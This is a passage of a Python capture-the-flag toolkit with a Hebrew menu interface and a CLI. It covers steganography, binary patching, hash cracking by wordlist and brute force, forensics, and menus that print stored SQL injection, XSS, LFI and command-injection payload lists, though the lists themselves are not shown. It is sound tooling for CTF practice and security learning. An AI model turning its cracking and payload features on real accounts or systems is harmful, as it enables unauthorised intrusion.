def tui_stego():
    console.print(Rule("[bold cyan]🖼 Steganography[/bold cyan]", style="cyan"))
    modes = Table(box=box.SIMPLE, show_header=False, padding=(0,2))
    modes.add_column("", style="bold purple", width=4)
    modes.add_column("", style="white", width=24)
    modes.add_column("", style="dim")
    modes.add_row("1", "LSB Extract",      "מחלץ הודעה נסתרת מתמונה (LSB)")
    modes.add_row("2", "LSB Hide",         "מסתיר הודעה בתמונה (LSB)")
    modes.add_row("3", "Metadata",         "EXIF ו-metadata מקובץ")
    modes.add_row("4", "Strings",          "מחלץ מחרוזות מקובץ")
    modes.add_row("5", "Magic Bytes",      "מזהה סוג קובץ אמיתי")
    console.print(modes)
    choice = Prompt.ask("[purple]בחר[/purple]", choices=["1","2","3","4","5"], default="1")
    path = Prompt.ask("[cyan]נתיב קובץ[/cyan]")

    if choice == "1":
        result = Stego.lsb_extract_image(path)
        print_result("LSB Hidden Message", result)
    elif choice == "2":
        msg = Prompt.ask("הודעה להסתיר")
        out = Prompt.ask("קובץ פלט", default="hidden.png")
        result = Stego.lsb_hide_image(path, msg, out)
        if isinstance(result, str) and not result.startswith("["):
            success(f"נשמר ב-{result}")
        else:
            error(result)
    elif choice == "3":
        meta = Stego.metadata(path)
        t = Table(box=box.SIMPLE, border_style="cyan")
        t.add_column("מפתח", style="cyan")
        t.add_column("ערך", style="white")
        for k, v in meta.items():
            t.add_row(k, str(v)[:80])
        console.print(t)
    elif choice == "4":
        data = read_file(path)
        strs = Binary.strings(data)
        print_result("Strings", "\n".join(strs[:50]))
    elif choice == "5":
        data = read_file(path)
        ftype = Stego.check_magic_bytes(data)
        magic = data[:8].hex()
        print_result("Magic Bytes", f"Type:  {ftype}\nMagic: {magic}")


def tui_binary():
    console.print(Rule("[bold cyan]💾 Binary Analysis[/bold cyan]", style="cyan"))
    modes = Table(box=box.SIMPLE, show_header=False, padding=(0,2))
    modes.add_column("", style="bold purple", width=4)
    modes.add_column("", style="white", width=24)
    modes.add_column("", style="dim")
    modes.add_row("1", "Hexdump",          "הצגה hex מעוצבת")
    modes.add_row("2", "Strings",          "מחרוזות קריאות")
    modes.add_row("3", "Find Flags",       "חיפוש CTF flags")
    modes.add_row("4", "Entropy",          "מדד אנטרופיה (מוצפן?)")
    modes.add_row("5", "Embedded Files",   "קבצים מוטמעים")
    modes.add_row("6", "Binary Info",      "מידע על ארכיטקטורה")
    modes.add_row("7", "Patch Bytes",      "שינוי בתים בינאריים")
    console.print(modes)
    choice = Prompt.ask("[purple]בחר[/purple]", choices=["1","2","3","4","5","6","7"], default="1")
    path = Prompt.ask("[cyan]נתיב קובץ[/cyan]")
    data = read_file(path)
    if not data: return

    if choice == "1":
        lines = int(Prompt.ask("שורות", default="32"))
        print_result("Hexdump", Binary.hexdump(data[:lines*16]))
    elif choice == "2":
        min_l = int(Prompt.ask("אורך מינימלי", default="6"))
        strs = Binary.strings(data, min_l)
        print_result(f"Strings ({len(strs)} נמצאו)", "\n".join(strs[:80]))
    elif choice == "3":
        prefix = Prompt.ask("prefix", default="CTF{")
        flags = Binary.find_flags(data, prefix)
        if flags:
            for f in flags: success(f)
        else:
            warn("לא נמצאו flags")
    elif choice == "4":
        ent = Binary.entropy(data)
        color = "red" if ent > 7.5 else "yellow" if ent > 6 else "green"
        console.print(f"\nEntropy: [{color}]{ent}[/{color}] / 8.0")
        if ent > 7.5:   warn("אנטרופיה גבוהה מאוד — הקובץ כנראה מוצפן/דחוס")
        elif ent > 6.0: info("אנטרופיה בינונית — ייתכן שחלק מוצפן")
        else:            success("אנטרופיה נמוכה — קובץ רגיל")
    elif choice == "5":
        found = Binary.find_embedded_files(data)
        if not found:
            info("לא נמצאו קבצים מוטמעים")
        else:
            t = Table(box=box.SIMPLE, border_style="cyan")
            t.add_column("Type"); t.add_column("Offset"); t.add_column("Ext")
            for f in found:
                t.add_row(f["type"], f["offset"], f["ext"])
            console.print(t)
            if Confirm.ask("לחלץ קבצים?"):
                Forensics.carve_files(path)
    elif choice == "6":
        print_result("Binary Info", Binary.disassemble_hint(data))
    elif choice == "7":
        offset = int(Prompt.ask("offset (decimal)"), 0)
        new_hex = Prompt.ask("בתים חדשים (hex)")
        new_bytes = bytes.fromhex(new_hex.replace(" ", ""))
        patched = Binary.patch_bytes(data, offset, new_bytes)
        out = path + ".patched"
        Path(out).write_bytes(patched)
        success(f"נשמר ב-{out}")


def tui_hash():
    console.print(Rule("[bold cyan]#️⃣  Hash Cracking[/bold cyan]", style="cyan"))
    modes = Table(box=box.SIMPLE, show_header=False, padding=(0,2))
    modes.add_column("", style="bold purple", width=4)
    modes.add_column("", style="white", width=24)
    modes.add_column("", style="dim")
    modes.add_row("1", "זיהוי Hash",       "מזהה אלגוריתם לפי אורך")
    modes.add_row("2", "Wordlist Crack",   "פענוח מול קובץ מילים")
    modes.add_row("3", "Common Passwords", "בדיקת סיסמאות נפוצות")
    modes.add_row("4", "Brute-Force",      "ניסיון כל הצירופים")
    modes.add_row("5", "Hash Text",        "מייצר hash לטקסט")
    console.print(modes)
    choice = Prompt.ask("[purple]בחר[/purple]", choices=["1","2","3","4","5"], default="1")

    if choice == "5":
        text = Prompt.ask("[cyan]טקסט[/cyan]")
        hashes = HashCrack.hash_text(text)
        t = Table(box=box.SIMPLE, border_style="green")
        t.add_column("Algorithm", style="cyan")
        t.add_column("Hash", style="white")
        for k, v in hashes.items():
            t.add_row(k, v)
        console.print(t)
        return

    target = Prompt.ask("[cyan]Hash לפענוח[/cyan]")
    algos = HashCrack.identify(target)
    info(f"אלגוריתם זוהה: [bold]{', '.join(algos)}[/bold]")
    algo = Prompt.ask("אלגוריתם", default=algos[0] if algos[0] != "unknown" else "md5")

    if choice == "1":
        pass  # כבר הצגנו למעלה
    elif choice == "2":
        wordlist = Prompt.ask("נתיב wordlist")
        with console.status("[red]פורץ...[/red]"):
            result = HashCrack.crack_wordlist(target, wordlist, algo)
        if result: success(f"נמצא! [bold green]{result}[/bold green]")
        else:      warn("לא נמצא בwordlist")
    elif choice == "3":
        with console.status("[red]בודק סיסמאות נפוצות...[/red]"):
            result = HashCrack.crack_common(target, algo)
        if result: success(f"נמצא! [bold green]{result}[/bold green]")
        else:      warn("לא נמצא בסיסמאות נפוצות")
    elif choice == "4":
        max_l = int(Prompt.ask("אורך מקסימלי (זהירות: 5+ איטי מאוד)", default="4"))
        charset_choice = Prompt.ask("charset", choices=["digits","lower","lower+digits","all"], default="lower+digits")
        charsets = {
            "digits":       string.digits,
            "lower":        string.ascii_lowercase,
            "lower+digits": string.ascii_lowercase + string.digits,
            "all":          string.ascii_letters + string.digits,
        }
        with console.status(f"[red]Brute-Force (max {max_l})...[/red]"):
            result = HashCrack.crack_bruteforce(target, algo, charsets[charset_choice], max_l)
        if result: success(f"נמצא! [bold green]{result}[/bold green]")
        else:      warn(f"לא נמצא עד אורך {max_l}")


def tui_web():
    console.print(Rule("[bold cyan]🌐 Web Exploitation[/bold cyan]", style="cyan"))
    modes = Table(box=box.SIMPLE, show_header=False, padding=(0,2))
    modes.add_column("", style="bold purple", width=4)
    modes.add_column("", style="white", width=24)
    modes.add_column("", style="dim")
    modes.add_row("1", "Headers Analysis",  "בדיקת headers אבטחה")
    modes.add_row("2", "SQLi Payloads",     "רשימת payloads לSQL injection")
    modes.add_row("3", "XSS Payloads",      "רשימת payloads לXSS")
    modes.add_row("4", "LFI Payloads",      "רשימת payloads לLFI")
    modes.add_row("5", "CMD Injection",     "רשימת payloads לcommand injection")
    modes.add_row("6", "robots/sitemap",    "בדיקת קבצים נסתרים")
    modes.add_row("7", "JWT Decode",        "פענוח JWT token")
    modes.add_row("8", "Wordlist Gen",      "יצירת wordlist מבוסס מילה")
    console.print(modes)
    choice = Prompt.ask("[purple]בחר[/purple]", choices=[str(i) for i in range(1,9)], default="1")

    def show_payloads(payloads, title):
        t = Table(title=title, box=box.ROUNDED, border_style="red")
        t.add_column("#", style="dim", width=5)
        t.add_column("Payload", style="white")
        for i, p in enumerate(payloads, 1):
            t.add_row(str(i), p)
        console.print(t)
        if Confirm.ask("לשמור לקובץ?"):
            save_output("\n".join(payloads), f"{title.lower().replace(' ','_')}.txt")

    if choice == "1":
        url = Prompt.ask("[cyan]URL[/cyan]")
        with console.status("[cyan]בודק headers...[/cyan]"):
            result = Web.analyze_headers(url)
        if "error" in result:
            error(result["error"]); return
        t = Table(box=box.ROUNDED, border_style="cyan")
        t.add_column("Header", style="cyan", width=30)
        t.add_column("Value", style="white")
        for k, v in result.get("found_headers", {}).items():
            t.add_row(k, str(v)[:60])
        console.print(t)
        if result.get("missing_security_headers"):
            warn("Headers אבטחה חסרים:")
            for h in result["missing_security_headers"]:
                console.print(f"  [red]✗[/red] {h}")
    elif choice == "2": show_payloads(Web.SQLI_PAYLOADS, "SQL Injection Payloads")
    elif choice == "3": show_payloads(Web.XSS_PAYLOADS,  "XSS Payloads")
    elif choice == "4": show_payloads(Web.LFI_PAYLOADS,  "LFI Payloads")
    elif choice == "5": show_payloads(Web.CMD_PAYLOADS,  "CMD Injection Payloads")
    elif choice == "6":
        url = Prompt.ask("[cyan]URL[/cyan]")
        with console.status("[cyan]סורק...[/cyan]"):
            result = Web.robots_sitemap(url)
        t = Table(box=box.SIMPLE, border_style="cyan")
        t.add_column("Path", style="cyan")
        t.add_column("Status", style="white", width=8)
        t.add_column("Size", style="dim", width=10)
        t.add_column("Preview", style="dim")
        for path, info_d in result.items():
            status = str(info_d.get("status",""))
            color  = "green" if status == "200" else "dim"
            preview = info_d.get("content","")[:40].replace("\n"," ")
            t.add_row(path, f"[{color}]{status}[/{color}]",
                      str(info_d.get("size","")), preview)
        console.print(t)
    elif choice == "7":
        token = Prompt.ask("[cyan]JWT Token[/cyan]")
        result = Web.decode_jwt(token)
        import json
        print_result("JWT Decoded", json.dumps(result, indent=2, ensure_ascii=False), "json")
    elif choice == "8":
        base = Prompt.ask("[cyan]מילה בסיסית[/cyan]")
        words = Web.generate_wordlist(base)
        print_result(f"Wordlist ({len(words)} מילים)", "\n".join(words[:30]))
        if Confirm.ask("לשמור לקובץ?"):
            save_output("\n".join(words), f"wordlist_{base}.txt")


def tui_forensics():
    console.print(Rule("[bold cyan]🔬 Forensics[/bold cyan]", style="cyan"))
    modes = Table(box=box.SIMPLE, show_header=False, padding=(0,2))
    modes.add_column("", style="bold purple", width=4)
    modes.add_column("", style="white", width=24)
    modes.add_column("", style="dim")
    modes.add_row("1", "File Info",         "מידע מלא + hash + אנטרופיה")
    modes.add_row("2", "Extract Strings",   "כל המחרוזות הקריאות")
    modes.add_row("3", "Carve Files",       "חילוץ קבצים מוטמעים")
    modes.add_row("4", "Timeline",          "זמני יצירה/שינוי/גישה")
    modes.add_row("5", "Find URLs/IPs",     "חיפוש כתובות ומיילים")
    modes.add_row("6", "Find Keys/Certs",   "חיפוש מפתחות ותעודות")
    console.print(modes)
    choice = Prompt.ask("[purple]בחר[/purple]", choices=["1","2","3","4","5","6"], default="1")
    path = Prompt.ask("[cyan]נתיב קובץ[/cyan]")

    if choice == "1":
        info_d = Forensics.file_info(path)
        t = Table(box=box.SIMPLE, border_style="purple")
        t.add_column("שדה", style="purple", width=14)
        t.add_column("ערך", style="white")
        for k, v in info_d.items():
            if isinstance(v, list):
                v = "\n".join(str(x) for x in v) if v else "—"
            t.add_row(k, str(v)[:80])
        console.print(t)
    elif choice == "2":
        min_l = int(Prompt.ask("אורך מינימלי", default="6"))
        strs = Forensics.extract_all_strings(path, min_l)
        print_result(f"Strings ({len(strs)} נמצאו)", "\n".join(strs[:100]))
        if Confirm.ask("לשמור הכל?"):
            save_output("\n".join(strs))
    elif choice == "3":
        Forensics.carve_files(path)
    elif choice == "4":
        tl = Forensics.timeline(path)
        t = Table(box=box.SIMPLE)
        t.add_column("אירוע", style="cyan")
        t.add_column("זמן", style="white")
        for k, v in tl.items():
            t.add_row(k, v)
        console.print(t)
    elif choice == "5":
        data = read_file(path)
        urls   = Forensics.find_urls(data)
        emails = Forensics.find_emails(data)
        ips    = Forensics.find_ips(data)
        if urls:   print_result("URLs", "\n".join(urls))
        if emails: print_result("Emails", "\n".join(emails))
        if ips:    print_result("IPs", "\n".join(ips))
        if not any([urls, emails, ips]):
            info("לא נמצא כלום")
    elif choice == "6":
        data = read_file(path)
        keys = Forensics.find_keys(data)
        if keys:
            for i, k in enumerate(keys):
                print_result(f"Key/Cert #{i+1}", k[:300])
        else:
            info("לא נמצאו מפתחות")


def tui_main():
    """לולאת התפריט הראשי."""
    banner()
    while True:
        console.print()
        console.print(Rule("[bold purple]תפריט ראשי[/bold purple]", style="purple"))
        menu = Table(box=box.ROUNDED, border_style="purple", show_header=False, padding=(0,2))
        menu.add_column("", style="bold purple", width=4, justify="center")
        menu.add_column("", style="bold white", width=22)
        menu.add_column("", style="dim")
        menu.add_row("1", "🔐 Crypto",       "Caesar · XOR · Base64 · ROT13 · Vigenère · Morse...")
        menu.add_row("2", "🖼  Stego",        "LSB Extract/Hide · Metadata · Magic Bytes")
        menu.add_row("3", "💾 Binary",        "Hexdump · Strings · Entropy · Embedded Files")
        menu.add_row("4", "#️⃣  Hash",          "Identify · Wordlist · Brute-Force · Generate")
        menu.add_row("5", "🌐 Web",           "Headers · SQLi · XSS · LFI · JWT · Robots")
        menu.add_row("6", "🔬 Forensics",     "File Info · Carve · Timeline · URLs · Keys")
        menu.add_row("0", "יציאה", "")
        console.print(menu)

        choice = Prompt.ask("[purple]בחר קטגוריה[/purple]",
                            choices=["0","1","2","3","4","5","6"], default="1")
        if choice == "0":
            console.print("[purple]Good luck! 🚩[/purple]")
            break

        console.print()
        try:
            {"1": tui_crypto, "2": tui_stego, "3": tui_binary,
             "4": tui_hash,   "5": tui_web,   "6": tui_forensics}[choice]()
        except KeyboardInterrupt:
            pass
        console.print()
        if not Confirm.ask("[dim]חזור לתפריט?[/dim]", default=True):
            console.print("[purple]Good luck! 🚩[/purple]")
            break


# ══════════════════════════════════════════════════════
#  CLI — שורת פקודה
# ══════════════════════════════════════════════════════

def cli_main():
    parser = argparse.ArgumentParser(
        description="CTF Toolkit — by rainbowcamel",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
דוגמאות:
  python3 ctf_toolkit.py crypto --mode caesar --text "Khoor" --shift 3 --decode
  python3 ctf_toolkit.py crypto --mode xor    --file cipher.bin --key 0x41
  python3 ctf_toolkit.py crypto --mode base64 --text "aGVsbG8=" --decode
  python3 ctf_toolkit.py hash   --crack secret.txt --hash 5f4dcc3b5aa765d61d8327de --algo md5
  python3 ctf_toolkit.py hash   --generate "password"
  python3 ctf_toolkit.py stego  --image photo.png --extract
  python3 ctf_toolkit.py stego  --image photo.png --hide "flag{secret}"
  python3 ctf_toolkit.py binary --file prog.bin --strings
  python3 ctf_toolkit.py binary --file prog.bin --flags
  python3 ctf_toolkit.py web    --sqli
  python3 ctf_toolkit.py web    --url http://target --headers
  python3 ctf_toolkit.py forensics --file suspicious.pdf
        """
    )
    sub = parser.add_subparsers(dest="category")

    # Crypto
    cr = sub.add_parser("crypto", help="הצפנה ופענוח")
    cr.add_argument("--mode", choices=["caesar","xor","base64","base32","base16","rot13","vigenere","atbash","morse","hex","binary","url","auto"])
    cr.add_argument("--text", help="טקסט קלט")
    cr.add_argument("--file", help="קובץ קלט")
    cr.add_argument("--shift", type=int, default=13, help="Caesar shift")
    cr.add_argument("--key", help="מפתח XOR (hex) או Vigenère")
    cr.add_argument("--decode", action="store_true")
    cr.add_argument("--bruteforce", action="store_true")

    # Hash
    hh = sub.add_parser("hash", help="Hash cracking")
    hh.add_argument("--crack", help="wordlist path")
    hh.add_argument("--hash", dest="target_hash", help="hash לפענוח")
    hh.add_argument("--algo", default="md5", help="אלגוריתם")
    hh.add_argument("--generate", help="טקסט לhash")
    hh.add_argument("--common", action="store_true", help="בדיקת נפוצות")
    hh.add_argument("--bruteforce", action="store_true")
    hh.add_argument("--maxlen", type=int, default=4)

    # Stego
    st = sub.add_parser("stego", help="Steganography")
    st.add_argument("--image", help="נתיב תמונה")
    st.add_argument("--extract", action="store_true")
    st.add_argument("--hide", help="הודעה להסתיר")
    st.add_argument("--output", default="hidden.png")
    st.add_argument("--meta", action="store_true")
    st.add_argument("--strings", action="store_true")

    # Binary
    bi = sub.add_parser("binary", help="ניתוח בינארי")
    bi.add_argument("--file", help="קובץ")
    bi.add_argument("--hexdump", action="store_true")
    bi.add_argument("--strings", action="store_true")
    bi.add_argument("--flags", action="store_true")
    bi.add_argument("--entropy", action="store_true")
    bi.add_argument("--embedded", action="store_true")
    bi.add_argument("--info", action="store_true")

    # Web
    wb = sub.add_parser("web", help="Web exploitation")
    wb.add_argument("--url", help="URL")
    wb.add_argument("--headers", action="store_true")
    wb.add_argument("--sqli", action="store_true")
    wb.add_argument("--xss", action="store_true")
    wb.add_argument("--lfi", action="store_true")
    wb.add_argument("--robots", action="store_true")
    wb.add_argument("--jwt", help="JWT token לפענוח")
    wb.add_argument("--wordlist", help="מילה בסיסית ל-wordlist")

    # Forensics
    fo = sub.add_parser("forensics", help="Forensics")
    fo.add_argument("--file", help="קובץ")
    fo.add_argument("--carve", action="store_true")
    fo.add_argument("--urls", action="store_true")

    args = parser.parse_args()

    if args.category == "crypto":
        text = args.text or (read_file(args.file).decode(errors="replace") if args.file else "")
        data = args.text.encode() if args.text else (read_file(args.file) if args.file else b"")

        if args.bruteforce:
            if args.mode == "xor":
                for r in Crypto.xor_bruteforce(data)[:5]:
                    print(f"[Key={r['hex_key']}] {r['result'][:80]}")
            else:
                for r in Crypto.caesar_bruteforce(text):
                    print(f"[shift={r['shift']:2d}] {r['result']}")
        elif args.mode == "auto":
            for k, v in Crypto.base_autodetect(text).items():
                print(f"[{k}] {v}")
            print(f"[ROT13] {Crypto.rot13(text)}")
        else:
            MODE_MAP = {
                "caesar":  lambda: Crypto.caesar(text, args.shift, args.decode),
                "rot13":   lambda: Crypto.rot13(text),
                "base64":  lambda: Crypto.base_decode(text, 64) if args.decode else Crypto.base_encode(text, 64),
                "base32":  lambda: Crypto.base_decode(text, 32) if args.decode else Crypto.base_encode(text, 32),
                "base16":  lambda: Crypto.base_decode(text, 16) if args.decode else Crypto.base_encode(text, 16),
                "vigenere":lambda: Crypto.vigenere(text, args.key or "", args.decode),
                "atbash":  lambda: Crypto.atbash(text),
                "morse":   lambda: Crypto.morse_decode(text) if args.decode else Crypto.morse_encode(text),
                "hex":     lambda: Crypto.from_hex(text) if args.decode else Crypto.to_hex(text),
                "binary":  lambda: Crypto.from_binary(text) if args.decode else Crypto.to_binary(text),
                "url":     lambda: Crypto.url_decode(text) if args.decode else Crypto.url_encode(text),
                "xor":     lambda: Crypto.xor(data, bytes.fromhex((args.key or "0x41").replace("0x",""))).decode(errors="replace"),
            }
            if args.mode in MODE_MAP:
                print(MODE_MAP[args.mode]())

    elif args.category == "hash":
        if args.generate:
            for algo, h in HashCrack.hash_text(args.generate).items():
                print(f"{algo:8}: {h}")
        elif args.target_hash:
            print(f"זיהוי: {', '.join(HashCrack.identify(args.target_hash))}")
            if args.crack:
                r = HashCrack.crack_wordlist(args.target_hash, args.crack, args.algo)
                print(f"{'נמצא: ' + r if r else 'לא נמצא'}")
            elif args.common:
                r = HashCrack.crack_common(args.target_hash, args.algo)
                print(f"{'נמצא: ' + r if r else 'לא נמצא'}")
            elif args.bruteforce:
                r = HashCrack.crack_bruteforce(args.target_hash, args.algo, max_len=args.maxlen)
                print(f"{'נמצא: ' + r if r else 'לא נמצא'}")

    elif args.category == "stego":
        if args.extract:
            print(Stego.lsb_extract_image(args.image))
        elif args.hide:
            print(Stego.lsb_hide_image(args.image, args.hide, args.output))
        elif args.meta:
            for k, v in Stego.metadata(args.image).items():
                print(f"{k}: {v}")
        elif args.strings:
            data = read_file(args.image)
            for s in Binary.strings(data):
                print(s)

    elif args.category == "binary":
        data = read_file(args.file)
        if args.hexdump:  print(Binary.hexdump(data))
        if args.strings:
            for s in Binary.strings(data): print(s)
        if args.flags:
            flags = Binary.find_flags(data)
            print("\n".join(flags) if flags else "לא נמצאו flags")
        if args.entropy:  print(f"Entropy: {Binary.entropy(data)}")
        if args.embedded:
            for f in Binary.find_embedded_files(data):
                print(f"{f['type']} at {f['offset']}")
        if args.info:     print(Binary.disassemble_hint(data))

    elif args.category == "web":
        if args.sqli:  [print(p) for p in Web.SQLI_PAYLOADS]
        if args.xss:   [print(p) for p in Web.XSS_PAYLOADS]
        if args.lfi:   [print(p) for p in Web.LFI_PAYLOADS]
        if args.headers and args.url:
            import json
            print(json.dumps(Web.analyze_headers(args.url), indent=2, ensure_ascii=False))
        if args.robots and args.url:
            import json
            print(json.dumps(Web.robots_sitemap(args.url), indent=2, ensure_ascii=False))
        if args.jwt:
            import json
            print(json.dumps(Web.decode_jwt(args.jwt), indent=2, ensure_ascii=False))
        if args.wordlist:
            [print(w) for w in Web.generate_wordlist(args.wordlist)]

    elif args.category == "forensics":
        data = read_file(args.file)
        info_d = Forensics.file_info(args.file)
        for k, v in info_d.items():
            print(f"{k}: {v}")
        if args.carve: Forensics.carve_files(args.file)
        if args.urls:
            for u in Forensics.find_urls(data): print(u)
    else:
        parser.print_help()


# ══════════════════════════════════════════════════════
#  ENTRY POINT
# ══════════════════════════════════════════════════════

if __name__ == "__main__":
    if len(sys.argv) == 1:
        tui_main()
    else:
        cli_main()
